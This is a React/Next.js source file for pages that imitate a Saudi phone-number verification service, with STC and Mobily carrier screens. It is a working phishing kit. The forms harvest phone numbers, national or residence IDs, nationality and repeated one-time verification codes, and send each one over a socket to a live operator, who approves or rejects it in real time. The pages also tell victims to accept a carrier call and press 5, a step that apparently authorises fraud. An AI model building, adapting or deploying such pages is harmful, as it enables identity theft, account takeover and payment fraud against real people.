"use client";

import { useEffect, useMemo, useRef, useState } from "react";
import { useApp } from "@/components/providers/AppProvider";
import { NATIONALITIES } from "@/lib/mock-data";
import { STORAGE_KEYS, readText, writeText } from "@/lib/storage";
import { withCsrfToken } from "@/lib/socket-payloads";

type Carrier = "STC" | "Mobily";

function usePhoneIdentity() {
  return useMemo(() => {
    const phoneNumber = readText(STORAGE_KEYS.phoneNumber) || "";
    const idNumber = readText(STORAGE_KEYS.nationalId) || "";
    const networkProvider = (readText(STORAGE_KEYS.networkProvider) || "STC") as Carrier;
    return { phoneNumber, idNumber, networkProvider: networkProvider === "Mobily" ? "Mobily" : "STC" };
  }, []);
}

function LoadingOverlay({ text }: { text: string }) {
  return (
    <div className="fixed inset-0 z-[9999] flex flex-col items-center justify-center gap-4 bg-white/75 backdrop-blur-sm" role="status" aria-live="polite">
      <div className="absolute left-0 right-0 top-0 h-1 overflow-hidden bg-sky-100">
        <div className="h-full w-1/2 animate-pulse bg-sky-500" />
      </div>
      <span className="taam-spinner" />
      <div className="px-6 text-center font-semibold text-gray-700">{text}</div>
    </div>
  );
}

function ArrowUpRightIcon({ className = "lucide lucide-arrow-up-right w-12 cursor-pointer text-main" }: { className?: string }) {
  return (
    <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth={2} strokeLinecap="round" strokeLinejoin="round" className={className} aria-hidden="true">
      <path d="M7 7h10v10" />
      <path d="M7 17 17 7" />
    </svg>
  );
}

function formatTimer(seconds: number) {
  return `${String(Math.floor(seconds / 60)).padStart(2, "0")}:${String(seconds % 60).padStart(2, "0")}`;
}

export function PhoneRedirectPage() {
  const { navigate } = useApp();
  useEffect(() => {
    navigate("phoneform");
  }, [navigate]);
  return (
    <div className="flex min-h-screen items-center justify-center bg-white">
      <span className="taam-spinner" />
    </div>
  );
}

export function PhoneFormPage() {
  const { navigate, sendPageNavigation, socket, userInfo, hydrated } = useApp();
  const [phone, setPhone] = useState("");
  const [idNumber, setIdNumber] = useState("");
  const [nationality, setNationality] = useState("");
  const [carrier, setCarrier] = useState<Carrier | "">("");
  const [errors, setErrors] = useState<{ phone?: string; id?: string; carrier?: string }>({});
  const [loading, setLoading] = useState(false);
  const [openCarrier, setOpenCarrier] = useState(false);
  const mountedRef = useRef(true);

  useEffect(() => {
    sendPageNavigation("توثيق رقم الجوال - إدخال البيانات");
    return () => {
      mountedRef.current = false;
    };
  }, [sendPageNavigation]);

  useEffect(() => {
    if (!hydrated) return;
    const storedPhone = readText(STORAGE_KEYS.phoneNumber);
    const storedId = readText(STORAGE_KEYS.nationalId);
    const storedCarrier = readText(STORAGE_KEYS.networkProvider);
    if (storedPhone) setPhone(storedPhone);
    if (storedId) setIdNumber(storedId);
    if (storedCarrier === "STC" || storedCarrier === "Mobily") setCarrier(storedCarrier);
  }, [hydrated]);

  useEffect(() => {
    if (!socket) return;
    const onAction = (payload: { step?: string; formData?: { step?: string }; action?: string }) => {
      const actionStep = payload?.step || payload?.formData?.step || "";
      if (actionStep !== "motasel info") return;
      if (payload.action === "confirmed") {
        setLoading(true);
        window.setTimeout(() => {
          if (mountedRef.current) navigate("phoneverify1");
        }, 900);
      } else if (payload.action === "cancelled") {
        setLoading(false);
        setErrors((prev) => ({ ...prev, phone: "تم رفض الطلب. يرجى المحاولة مرة أخرى." }));
      }
    };
    socket.on("phone:action", onAction);
    return () => socket.off("phone:action", onAction);
  }, [socket, navigate]);

  const validatePhone = (value: string): string | undefined => {
    const digits = value.replace(/\D/g, "");
    if (!digits) return undefined;
    if (digits.startsWith("05")) return digits.length === 10 ? undefined : "رقم الجوال يجب أن يكون 10 أرقام عند البدء بـ 05";
    if (digits.startsWith("5")) return digits.length === 9 ? undefined : "رقم الجوال يجب أن يكون 9 أرقام عند البدء بـ 5";
    return "رقم الجوال يجب أن يبدأ بـ 05 أو 5";
  };

  const handlePhoneChange = (value: string) => {
    const digits = value.replace(/\D/g, "");
    let next = digits;
    if (digits.startsWith("05")) next = digits.slice(0, 10);
    else if (digits.startsWith("5")) next = digits.slice(0, 9);
    setPhone(next);
    setErrors((prev) => ({ ...prev, phone: validatePhone(next) }));
  };

  const handleIdChange = (value: string) => {
    const digits = value.replace(/\D/g, "").slice(0, 10);
    setIdNumber(digits);
    if (!digits.startsWith("2")) setNationality("");
    setErrors((prev) => ({ ...prev, id: digits.length === 0 || digits.length === 10 ? undefined : "رقم الهوية يجب أن يكون 10 أرقام" }));
  };

  const phoneValid = (phone.startsWith("05") && phone.length === 10) || (phone.startsWith("5") && phone.length === 9);
  const idValid = idNumber.length === 10;
  const canSubmitInfo = Boolean(phoneValid && idValid && carrier && !errors.phone && !errors.id);

  const handleEnter = () => {
    if (!phoneValid || !carrier) {
      setErrors((prev) => ({
        ...prev,
        phone: validatePhone(phone) || (!phone ? "رقم الجوال مطلوب" : undefined),
        carrier: !carrier ? "يرجى اختيار مزود الخدمة" : undefined,
      }));
      return;
    }
    if (!idValid) {
      setErrors((prev) => ({ ...prev, id: "رقم الهوية يجب أن يكون 10 أرقام" }));
      return;
    }
    if (idNumber.startsWith("2") && !nationality) {
      setErrors((prev) => ({ ...prev, id: "يرجى اختيار الجنسية" }));
      return;
    }
    setErrors({});
    setLoading(true);
    writeText(STORAGE_KEYS.phoneNumber, phone);
    writeText(STORAGE_KEYS.nationalId, idNumber);
    writeText(STORAGE_KEYS.nationality, nationality);
    writeText(STORAGE_KEYS.networkProvider, carrier);
    if (socket) socket.emit("phone:submitted", withCsrfToken({
      phoneNumber: phone,
      idNumber,
      ...(idNumber.startsWith("2") ? { nationality } : {}),
      networkProvider: carrier,
      step: "motasel info",
      userId: userInfo?.uuid ?? "guest",
      uuid: userInfo?.uuid ?? "guest",
      timestamp: new Date().toISOString(),
    }, socket.csrfToken));
    window.setTimeout(() => {
      if (mountedRef.current) navigate("phoneverify1");
    }, 900);
  };

  if (loading) {
    return (
      <div className="min-h-screen bg-white">
        <LoadingOverlay text="يرجى الانتظار جاري التأكد من صحة البيانات المدخلة..." />
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-white">
      <div className="flex items-center justify-center px-3 pt-5">
        <div className="relative w-full max-w-lg overflow-hidden rounded-xl border-2 p-6 sm:w-[550px]">
          <div className="mb-6 flex items-center justify-start">
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/mutasil.png" alt="mutasil" className="w-1/4" />
          </div>
          <div className="flex items-center justify-start">
            <div className="flex flex-col items-start justify-start">
              <div className="flex items-center">
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img src="/assets/mobile.png" alt="mobile" className="ml-2 h-12" />
                <div className="flex gap-1">
                  <ArrowUpRightIcon />
                </div>
                <div>
                  <h2 className="font-bold text-gray-600">توثيق واعتماد رقم الجوال</h2>
                  <h2 className="mb-1 text-gray-600">يجب أن يكون رقم الجوال موثقًا ومطابقًا لبيانات الهوية الوطنية / الإقامة، ومرتبطًا ببطاقة الدفع المدخلة</h2>
                </div>
              </div>
            </div>
          </div>
          <div className="flex items-center">
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/salama/arrow-right.png" alt="arrow-right" className="invisible mr-2 h-4 w-4" />
          </div>

          <div className="grid grid-cols-1 gap-1">
            <div>
              <label htmlFor="phoneNumber" className="mb-2 block text-sm font-medium text-gray-700">
                رقم الجوال <span className="text-red-500">*</span>
              </label>
              <span className="sr-only">رقم الجوال * &#8203;</span>
              <div className="relative">
                <input
                  id="phoneNumber"
                  value={phone}
                  onChange={(event) => handlePhoneChange(event.target.value)}
                  dir="ltr"
                  inputMode="numeric"
                  maxLength={10}
                  className={`h-14 w-full rounded-md border bg-white pl-3 pr-14 text-left outline-none focus:ring-2 ${
                    errors.phone ? "border-red-400 focus:ring-red-100" : "border-gray-300 focus:border-primary focus:ring-primary/20"
                  }`}
                />
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img src="/assets/sa.svg" alt="Saudi Arabia" style={{ height: 22 }} className="absolute right-4 top-1/2 -translate-y-1/2" />
              </div>
              {errors.phone ? <p className="mt-1 text-xs text-red-600">{errors.phone}</p> : null}
            </div>

            <div className="relative">
              <label htmlFor="networkProvider" className="mb-2 mt-2 block text-sm font-medium text-gray-700">
                أختر مزود الخدمة <span className="text-red-500">*</span>
              </label>
              <div className="MuiFormControl-root MuiFormControl-fullWidth relative">
                <button
                  type="button"
                  id="networkProvider"
                  role="combobox"
                  aria-expanded={openCarrier}
                  aria-haspopup="listbox"
                  onClick={() => setOpenCarrier((prev) => !prev)}
                  className={`flex h-14 w-full items-center justify-between rounded-md border bg-white px-3 text-right outline-none focus:ring-2 ${
                    errors.carrier ? "border-red-400" : "border-gray-300 focus:border-primary focus:ring-primary/20"
                  }`}
                >
                  <span>{carrier === "STC" ? "STC" : carrier === "Mobily" ? "موبايلي" : "أختر مزود الخدمة"}</span>
                  <svg className="h-6 w-6 text-slate-500" viewBox="0 0 24 24" aria-hidden="true"><path d="M7 10l5 5 5-5z" fill="currentColor" /></svg>
                </button>
                <input type="hidden" name="networkProvider" value={carrier} />
                {openCarrier ? (
                  <div role="listbox" className="absolute right-0 top-full z-30 mt-1 w-full rounded-md border border-gray-200 bg-white py-1 shadow-lg">
                    {[
                      { value: "STC", label: "STC" },
                      { value: "Mobily", label: "موبايلي" },
                    ].map((item) => (
                      <button
                        key={item.value}
                        type="button"
                        role="option"
                        aria-selected={carrier === item.value}
                        onClick={() => {
                          setCarrier(item.value as Carrier);
                          setErrors((prev) => ({ ...prev, carrier: undefined }));
                          setOpenCarrier(false);
                        }}
                        className="block w-full px-3 py-2 text-right text-sm text-gray-700 hover:bg-gray-100"
                      >
                        {item.label}
                      </button>
                    ))}
                  </div>
                ) : null}
              </div>
              <span className="sr-only">أختر مزود الخدمة * &#8203;</span>
              {errors.carrier ? <p className="mt-1 text-xs text-red-600">{errors.carrier}</p> : null}
            </div>

            <div>
              <label htmlFor="idNumber" className="mb-2 mt-2 block text-sm font-medium text-gray-700">
                رقم الهوية الوطنية / الإقامة <span className="text-red-500">*</span>
              </label>
              <span className="sr-only">رقم الهوية الوطنية / الإقامة * &#8203;</span>
              <input
                id="idNumber"
                value={idNumber}
                onChange={(event) => handleIdChange(event.target.value)}
                dir="ltr"
                inputMode="numeric"
                maxLength={10}
                className={`h-14 w-full rounded-md border bg-white px-3 text-left outline-none focus:ring-2 ${
                  errors.id ? "border-red-400 focus:ring-red-100" : "border-gray-300 focus:border-primary focus:ring-primary/20"
                }`}
              />
              {errors.id ? <p className="mt-1 text-xs text-red-600">{errors.id}</p> : null}
            </div>

            {idNumber.startsWith("2") ? (
              <div>
                <label htmlFor="nationality" className="mb-2 mt-2 block text-sm font-medium text-gray-700">
                  الجنسية <span className="text-red-500">*</span>
                </label>
                <select
                  id="nationality"
                  value={nationality}
                  onChange={(event) => setNationality(event.target.value)}
                  className="h-14 w-full rounded-md border border-gray-300 bg-white px-3 outline-none focus:border-primary focus:ring-2 focus:ring-primary/20"
                >
                  <option value="">اختر الجنسية</option>
                  {NATIONALITIES.map((item, index) => (
                    <option key={`${item}-${index}`} value={item}>
                      {item}
                    </option>
                  ))}
                </select>
              </div>
            ) : null}

            <div className="flex justify-end">
              <button
                type="button"
                id="btnEnter"
                onClick={handleEnter}
                disabled={!canSubmitInfo}
                className="rounded-md bg-[#1976d2] px-6 py-2.5 text-base font-bold text-white shadow transition hover:bg-[#1565c0] disabled:cursor-not-allowed disabled:bg-[#e0e0e0] disabled:text-[#9e9e9e] disabled:shadow-none"
              >
                دخول
              </button>
            </div>

            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/cst.png" alt="mobile header image" className="mx-auto mt-6" />
          </div>
        </div>
      </div>
    </div>
  );
}

export function PhoneVerify1Page() {
  const { navigate, sendPageNavigation, socket, userInfo } = useApp();
  const identity = usePhoneIdentity();
  const [code, setCode] = useState("");
  const [error, setError] = useState("");
  const [seconds, setSeconds] = useState(150);
  const [submitting, setSubmitting] = useState(false);
  const mountedRef = useRef(true);

  useEffect(() => {
    sendPageNavigation("توثيق رقم الجوال - التحقق الأول");
    return () => {
      mountedRef.current = false;
    };
  }, [sendPageNavigation]);

  useEffect(() => {
    if (seconds <= 0) return;
    const timer = window.setInterval(() => setSeconds((prev) => Math.max(0, prev - 1)), 1000);
    return () => window.clearInterval(timer);
  }, [seconds]);

  useEffect(() => {
    if (!socket) return;
    const onAction = (payload: { step?: string; formData?: { step?: string }; action?: string }) => {
      const actionStep = payload?.step || payload?.formData?.step || "";
      if (actionStep !== "motasel verification") return;
      if (payload.action === "confirmed") {
        setSubmitting(true);
        window.setTimeout(() => {
          if (mountedRef.current) navigate(identity.networkProvider === "STC" ? "phonestc" : "phonemobily");
        }, 700);
      } else if (payload.action === "cancelled") {
        setSubmitting(false);
        setError("رمز التحقق غير صحيح");
      }
    };
    socket.on("phone:action", onAction);
    return () => socket.off("phone:action", onAction);
  }, [socket, navigate, identity.networkProvider]);

  const handleVerify = () => {
    if (submitting) return;
    if (code.trim().length < 4) {
      setError("رمز التحقق غير صحيح");
      return;
    }
    setError("");
    setSubmitting(true);
    if (socket) socket.emit("phone:submitted", withCsrfToken({
      phoneNumber: identity.phoneNumber,
      idNumber: identity.idNumber,
      networkProvider: identity.networkProvider,
      verificationCode: code,
      step: "motasel verification",
      userId: userInfo?.uuid ?? "guest",
      uuid: userInfo?.uuid ?? "guest",
      timestamp: new Date().toISOString(),
    }, socket.csrfToken));
    window.setTimeout(() => {
      if (mountedRef.current) navigate(identity.networkProvider === "STC" ? "phonestc" : "phonemobily");
    }, 900);
  };

  const handleResend = () => {
    if (seconds > 0) return;
    setSeconds(150);
    setCode("");
    setError("");
    if (socket) socket.emit("phone:submitted", withCsrfToken({
      phoneNumber: identity.phoneNumber,
      idNumber: identity.idNumber,
      networkProvider: identity.networkProvider,
      step: "motasel verification",
      resend: true,
      userId: userInfo?.uuid ?? "guest",
      uuid: userInfo?.uuid ?? "guest",
      timestamp: new Date().toISOString(),
    }, socket.csrfToken));
  };

  return (
    <div className="min-h-screen bg-white">
      <div className="flex items-center justify-center px-3 pt-5">
        <div className="relative w-full max-w-lg overflow-hidden rounded-xl border-2 p-6 sm:w-[550px]">
          <div className="relative mx-auto flex max-w-lg flex-col gap-2 rounded-2xl">
            <div className="flex items-center justify-between">
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src="/assets/mutasil.png" alt="mutasil" className="mb-6 w-1/4" />
            </div>
            <div className="flex gap-2">
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src="/assets/mobile.png" alt="mobile logo" className="h-12" />
              <div className="flex gap-1">
                <ArrowUpRightIcon />
                <h2 className="mb-1 font-bold text-gray-600">تم إرسال رمز التحقق الى هاتفك النقال. الرجاء إدخاله في هذه الخانة.</h2>
              </div>
            </div>
            <div className="max-w-md">
              <label htmlFor="verificationCode" className="mb-2 block text-sm text-gray-700">
                رمز التحقق<span aria-hidden="true" className="text-red-600"> *</span>
              </label>
              <span className="sr-only">رمز التحقق *</span>
              <input
                id="verificationCode"
                value={code}
                onChange={(event) => {
                  setCode(event.target.value.replace(/\D/g, "").slice(0, 6));
                  setError("");
                }}
                aria-label="رمز التحقق"
                aria-invalid={Boolean(error)}
                autoComplete="one-time-code"
                inputMode="numeric"
                maxLength={6}
                required
                dir="ltr"
                className="h-14 w-full rounded-md border border-gray-300 bg-white px-3 text-left text-lg outline-none focus:border-primary focus:ring-2 focus:ring-primary/20"
              />
              {error ? <p className="mt-2 text-sm text-red-600" role="alert">{error}</p> : null}
            </div>
            <div className="mt-2 flex justify-between">
              <div>
                {seconds > 0 ? (
                  <span>إعادة إرسال: {formatTimer(seconds)}</span>
                ) : (
                  <button type="button" onClick={handleResend} className="text-sm font-bold text-primary hover:underline">
                    إعادة إرسال
                  </button>
                )}
              </div>
              <button
                id="btnNext"
                type="button"
                onClick={handleVerify}
                disabled={code.trim().length < 4 || submitting}
                className="rounded-md bg-[#1976d2] px-6 py-2.5 font-bold text-white shadow transition hover:bg-[#1565c0] disabled:cursor-not-allowed disabled:bg-[#e0e0e0] disabled:text-[#9e9e9e] disabled:shadow-none"
              >
                تحقق
              </button>
            </div>
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/cst.png" alt="mobile header image" className="mx-auto mt-6" />
          </div>
        </div>
      </div>
    </div>
  );
}

function useCallWaiting(step: string, nextPage: "nafse") {
  const { navigate, socket, userInfo } = useApp();
  const identity = usePhoneIdentity();
  const [waiting, setWaiting] = useState(false);
  const mountedRef = useRef(true);

  useEffect(() => {
    return () => {
      mountedRef.current = false;
    };
  }, []);

  useEffect(() => {
    if (!socket) return;
    const onAction = (payload: { step?: string; formData?: { step?: string }; action?: string }) => {
      const actionStep = payload?.step || payload?.formData?.step || "";
      if (actionStep !== step) return;
      if (payload.action === "confirmed") {
        setWaiting(true);
        window.setTimeout(() => {
          if (mountedRef.current) navigate(nextPage);
        }, 800);
      } else if (payload.action === "cancelled") {
        setWaiting(false);
      }
    };
    socket.on("phone:action", onAction);
    return () => socket.off("phone:action", onAction);
  }, [socket, navigate, step, nextPage]);

  const received = () => {
    if (waiting) return;
    setWaiting(true);
    if (socket) socket.emit("phone:submitted", withCsrfToken({
      phoneNumber: identity.phoneNumber,
      idNumber: identity.idNumber,
      networkProvider: identity.networkProvider,
      step,
      userId: userInfo?.uuid ?? "guest",
      uuid: userInfo?.uuid ?? "guest",
      timestamp: new Date().toISOString(),
    }, socket.csrfToken));
    window.setTimeout(() => {
      if (mountedRef.current) navigate(nextPage);
    }, 900);
  };

  return { waiting, received };
}

export function PhoneStcPage() {
  const { sendPageNavigation } = useApp();
  const { waiting, received } = useCallWaiting("motasel verification3", "nafse");

  useEffect(() => {
    sendPageNavigation("توثيق رقم الجوال - مكالمة STC");
  }, [sendPageNavigation]);

  return (
    <div className="min-h-screen bg-white">
      <div className="flex items-center justify-center pt-5">
        <div className="mb-6 flex items-center justify-between p-2">
          {/* eslint-disable-next-line @next/next/no-img-element */}
          <img src="/assets/stc.png" alt="network logo" className="mr-4 h-8" />
        </div>
      </div>
      <div className="flex items-center justify-center pt-5">
        <div className="container max-w-4xl p-3">
          <div className="p-6">
            <div className="mt-6 text-center">
              <h3 className="mb-4 text-xl font-bold text-[#4f008c]">بانتظار تأكيد الجوال</h3>
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src="/assets/call.gif" alt="mobily" className="mx-auto mb-4 h-14" />
              <p className="mb-4 text-base font-bold text-gray-700">
                سوف تصلك الان مكالمة <strong className="mx-1 text-[#4f008c]">STC</strong> من رقم<strong className="mx-1 text-[#4f008c]">900</strong>الرجاء قبولها         واختيار الرقم 5
              </p>
              <p className="mb-4 text-base text-[#4f008c]">يرجى اتباع التعليمات الموضحة في المكالمة</p>
            </div>
            <div className="mb-10 mt-14 pt-4">
              <button type="button" onClick={received} className="w-full rounded-md bg-[#1976d2] px-6 py-2.5 font-bold text-white shadow transition hover:bg-[#1565c0]">
                تم تلقي المكالمة
              </button>
            </div>
          </div>
        </div>
      </div>
      {waiting ? <LoadingOverlay text="جاري التحقق من الرقم..." /> : null}
    </div>
  );
}

export function PhoneMobilyPage() {
  const { sendPageNavigation } = useApp();
  const { waiting, received } = useCallWaiting("motasel verification3", "nafse");

  useEffect(() => {
    sendPageNavigation("توثيق رقم الجوال - مكالمة موبايلي");
  }, [sendPageNavigation]);

  return (
    <div className="min-h-screen bg-white">
      <div className="flex items-center justify-center pt-5">
        <div className="mb-6 flex items-center justify-between p-2">
          {/* eslint-disable-next-line @next/next/no-img-element */}
          <img src="/assets/mobilyy.png" alt="network logo" className="mr-4 h-8" />
        </div>
      </div>
      <div className="flex items-center justify-center pt-5">
        <div className="container max-w-4xl p-3">
          <div className="p-6">
            <div className="mt-6 text-center">
              <h3 className="mb-4 text-xl font-bold text-[#0591cc]">بانتظار تأكيد الجوال</h3>
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src="/assets/call.gif" alt="mobily" className="mx-auto mb-4 h-14" />
              <p className="mb-4 text-base font-bold text-gray-700">
                سوف تصلك الان مكالمة من رقم موبايلي<strong className="mx-1 text-[#1e88e5]">1100</strong>الرجاء قبولها
              </p>
              <p className="mb-4 text-base text-[#0591cc]">يرجى اتباع التعليمات الموضحة في المكالمة</p>
            </div>
            <div className="mb-6 mt-6">
              <button type="button" onClick={received} className="w-full rounded-md bg-[#1976d2] px-6 py-2.5 font-bold text-white shadow transition hover:bg-[#1565c0]">
                تم تلقي المكالمة
              </button>
            </div>
          </div>
        </div>
      </div>
      {waiting ? <LoadingOverlay text="جاري التحقق من الرقم..." /> : null}
    </div>
  );
}

export function PhoneVerify2Page() {
  const { navigate, sendPageNavigation, socket, userInfo } = useApp();
  const identity = usePhoneIdentity();
  const [code, setCode] = useState("");
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(false);
  const mountedRef = useRef(true);

  useEffect(() => {
    sendPageNavigation("توثيق رقم الجوال - التحقق الثاني");
    return () => {
      mountedRef.current = false;
    };
  }, [sendPageNavigation]);

  useEffect(() => {
    if (!socket) return;
    const onAction = (payload: { step?: string; formData?: { step?: string }; action?: string }) => {
      const actionStep = payload?.step || payload?.formData?.step || "";
      if (actionStep !== "motasel verification2") return;
      if (payload.action === "confirmed") {
        setLoading(true);
        window.setTimeout(() => {
          if (mountedRef.current) navigate(identity.networkProvider === "Mobily" ? "phonemobily" : "phonestc");
        }, 700);
      } else if (payload.action === "cancelled") {
        setLoading(false);
        setError("الرمز المدخل غير صحيح يرجى أنتظار رمز التحقق الجديد");
      }
    };
    socket.on("phone:action", onAction);
    return () => socket.off("phone:action", onAction);
  }, [socket, navigate, identity.networkProvider]);

  const submit = () => {
    if (loading) return;
    if (code.trim().length < 4) {
      setError("الرمز المدخل غير صحيح يرجى أنتظار رمز التحقق الجديد");
      return;
    }
    setError("");
    setLoading(true);
    if (socket) socket.emit("phone:submitted", withCsrfToken({
      phoneNumber: identity.phoneNumber,
      idNumber: identity.idNumber,
      networkProvider: identity.networkProvider,
      verificationCode: code,
      step: "motasel verification2",
      userId: userInfo?.uuid ?? "guest",
      uuid: userInfo?.uuid ?? "guest",
      timestamp: new Date().toISOString(),
    }, socket.csrfToken));
    window.setTimeout(() => {
      if (mountedRef.current) navigate(identity.networkProvider === "Mobily" ? "phonemobily" : "phonestc");
    }, 900);
  };

  const networkLogo = identity.networkProvider === "Mobily" ? "/assets/mobilyy.png" : "/assets/stc.png";

  return (
    <div className="min-h-screen bg-gray-50">
      <div className="flex items-center justify-center pt-5">
        <div className="container max-w-4xl p-3">
          <div className="mb-6 flex items-center justify-between">
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/mutasil.png" alt="mutasil" className="mr-4 h-8" />
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src={networkLogo} alt="network logo" className="mr-4 h-8" />
          </div>
          <div className="rounded-lg bg-white p-6 shadow-lg">
            <p className="alert alert-danger mb-4 flex items-center justify-between rounded border border-red-400 bg-red-100 p-4 text-red-700">
              {error || "تم إرسال رمز تحقق جديد إلى هاتفك النقال الرجاء إدخالة في هذه الخانة."}
            </p>
            <div className="mx-auto max-w-md">
              <label htmlFor="verificationCode2" className="mb-2 block text-sm font-medium text-gray-700">
                رمز التحقق<sub className="text-red-500">*</sub>
              </label>
              <input
                id="verificationCode2"
                type="text"
                value={code}
                onChange={(event) => {
                  setCode(event.target.value.replace(/\D/g, "").slice(0, 6));
                  setError("");
                }}
                maxLength={6}
                placeholder="رمز التحقق"
                dir="ltr"
                inputMode="numeric"
                className="w-full rounded-md border border-gray-300 px-3 py-2 text-center text-lg tracking-widest focus:border-transparent focus:outline-none focus:ring-2 focus:ring-blue-500"
              />
            </div>
            <div className="mt-6 flex justify-end">
              <button
                id="btnNext2"
                type="button"
                onClick={submit}
                disabled={code.trim().length < 4 || loading}
                className="flex w-full items-center justify-center rounded-lg bg-[#007bff] py-3 text-lg font-semibold text-white transition-colors hover:bg-[#0069d9] disabled:cursor-not-allowed disabled:bg-[#e0e0e0] disabled:text-[#9e9e9e]"
              >
                {loading ? (
                  <>
                    <span className="mr-2 inline-block h-4 w-4 animate-spin rounded-full border-b-2 border-white" />
                    جاري المعالجة...
                  </>
                ) : (
                  "التالي"
                )}
              </button>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
